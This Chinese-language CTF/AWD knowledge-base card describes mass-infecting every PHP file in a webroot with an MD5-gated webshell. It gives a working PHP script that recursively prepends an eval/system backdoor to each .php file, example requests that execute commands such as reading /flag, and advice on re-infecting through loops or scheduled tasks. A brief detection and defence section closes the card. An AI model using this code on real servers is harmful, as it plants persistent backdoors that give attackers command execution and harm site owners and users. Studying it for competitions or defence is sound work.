---
id: ctf-web-awd-php-webroot-mass-infect-md5-backdoor
title: AWD 全站 PHP 文件感染：遍历 webroot 给每个 .php 头部 prepend MD5 门禁后门，删单文件不影响其余
type: scenario
domain: ctf
path: ctf/web
technique: awd-php-webroot-mass-infect-md5-backdoor
tags:
- ctf
- awd
- webshell
- php
- persistence
- mass-infection
- md5
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1260
  verified_at: '2026-12-14T16:52:22+08:00'
  notes: 已对照原文核对：遍历目录给所有 php 文件头部 prepend MD5 门禁后门（md5(pass) 校验 + eval/system 执行）与原文一致；卡片 PoC 以占位符重建遍历逻辑，未保留真实口令；原文未标注版本。
url: /docs/ctf/web/ctf-web-awd-php-webroot-mass-infect-md5-backdoor/
draft: false
kb_aliases:
- 全站种马
- 批量感染 PHP 文件
- 文件头 prepend 后门
- MD5 门禁不死马
- 遍历目录种马
- 循环感染
---

## 一句话结论

AWD 中拿到一台靶机的 PHP 执行/文件写权限后，遍历 webroot 下所有 `.php` 文件，在每个文件头部 prepend 一段 `if (md5($_REQUEST['pass'])==='<hash>'){@eval($_REQUEST['code']);@system($_REQUEST['sys']);}` 后门；这样每个 PHP 页面都变成带口令门禁的 webshell，清理单个已知文件不影响其余后门，配合循环/定时脚本还能在被删后重新感染。

## 原理

- **头部 prepend 即生效**：PHP 文件从上到下执行，插入在文件头部的代码先于原业务逻辑执行；访问任意页面带上 `pass`/`code`/`sys` 参数即可执行代码或命令，业务页面仍能正常工作，隐蔽性较好。
- **MD5 口令门禁降低被复用风险**：文件里只存 `md5($_REQUEST['pass']) == '<hash>'`，不出现明文口令；对手即使拿到马文件，也要先反查/爆破 hash 才能使用（弱口令仍可能被彩虹表还原）。
- **全量感染扩大后门面**：遍历 webroot 所有 `.php` 文件逐个插入，后门数量最大化；防守方只删除已知的某个 webshell 文件时，其他页面里的后门仍在，需全量扫描文件头才能清除。
- **与不死马结合**：再用循环脚本/定时任务定期检查并重新插入（或参考 chmod 0444 循环写回），可在文件被删除/覆盖后恢复。
- **为什么成立**：PHP 解释器按文件内容执行，文件头注入等价于在每个入口挂后门；Web 目录对 Web 用户可写时，攻击者具备持续写入条件。

## 触发条件

- 已获得目标 PHP 代码执行或任意文件写权限（上传、写入原语、RCE 等）；
- webroot 可遍历且 `.php` 文件对当前用户可写；
- 可选：能维持循环进程/定时任务以反复感染。

## 利用步骤

1. 定位 webroot（`$_SERVER['DOCUMENT_ROOT']`、配置文件、`/proc/self/cwd` 等）。
2. 递归遍历所有 `.php` 文件，检查文件内容是否已含后门标记，未含则在头部插入后门代码。
3. 访问任意页面，带 `pass=<口令>&code=system('id');` 或 `sys=id` 验证。
4. 用循环脚本/计划任务定期重新执行感染，覆盖被清理或新上传的文件。
5. 清理时需要全量比对文件头/哈希，而不是只删已知 webshell 文件。

## PoC

```php
<?php
// 后门片段（文章中的形式）：插入到每个 .php 文件头部
// <?php if (md5($_REQUEST['pass'])==="<hash>"){@eval($_REQUEST['code']);@system($_REQUEST['sys']);} ?>
$shell = '<?php if (md5($_REQUEST["pass"])==="<hash>"){@eval($_REQUEST["code"]);@system($_REQUEST["sys"]);} ?>';
$root  = $_SERVER['DOCUMENT_ROOT'];
foreach (new RecursiveIteratorIterator(new RecursiveDirectoryIterator($root)) as $f) {
    if (!$f->isFile() || !preg_match('/\.php$/i', $f->getPathname())) continue;
    $c = file_get_contents($f->getPathname());
    if (strpos($c, '<hash>') === false) {
        file_put_contents($f->getPathname(), $shell . $c);
    }
}
```

```text
# 使用
GET /any.php?pass=<明文口令>&code=system('cat /flag');
GET /any.php?pass=<明文口令>&sys=cat /flag
```

## 变体与关联

- 单文件 MD5/UA/IP 门禁与防复用思路：见 [[ctf-web-awd-webshell-md5-ua-ip-reuse-gate]]。
- 单文件循环重写 + chmod 0444 的不死马：见 [[pentest-persistence-php-rewrite-loop-chmod-444-file-lock]]。
- 通过 php-fpm `auto_prepend_file` 的内存马（不落盘、全站生效）：见 [[pentest-persistence-php-fpm-admin-value-autoprepend-memory-shell]]。
- 防守侧文件完整性监控与自动恢复：见 [[defense-detection-awd-webroot-realtime-integrity-monitor-auto-restore]]。

## 检测与防御

- Webroot 文件完整性监控：定期记录/比对 `.php` 文件哈希与文件头，发现头部出现 `eval`/`system`/`md5($_REQUEST` 等特征立即告警并恢复。
- 收紧 Web 目录写权限，禁止 Web 用户修改自身代码目录；上传目录与代码目录分离并禁止 PHP 执行。
- 禁用/限制 `eval`、`system` 等危险函数（disable_functions），部署 WAF 检测请求参数中的 `pass`/`code`/`sys` 组合。
- 比赛/应急响应时全量扫描文件头与最近修改时间，而不是只删已知 webshell。
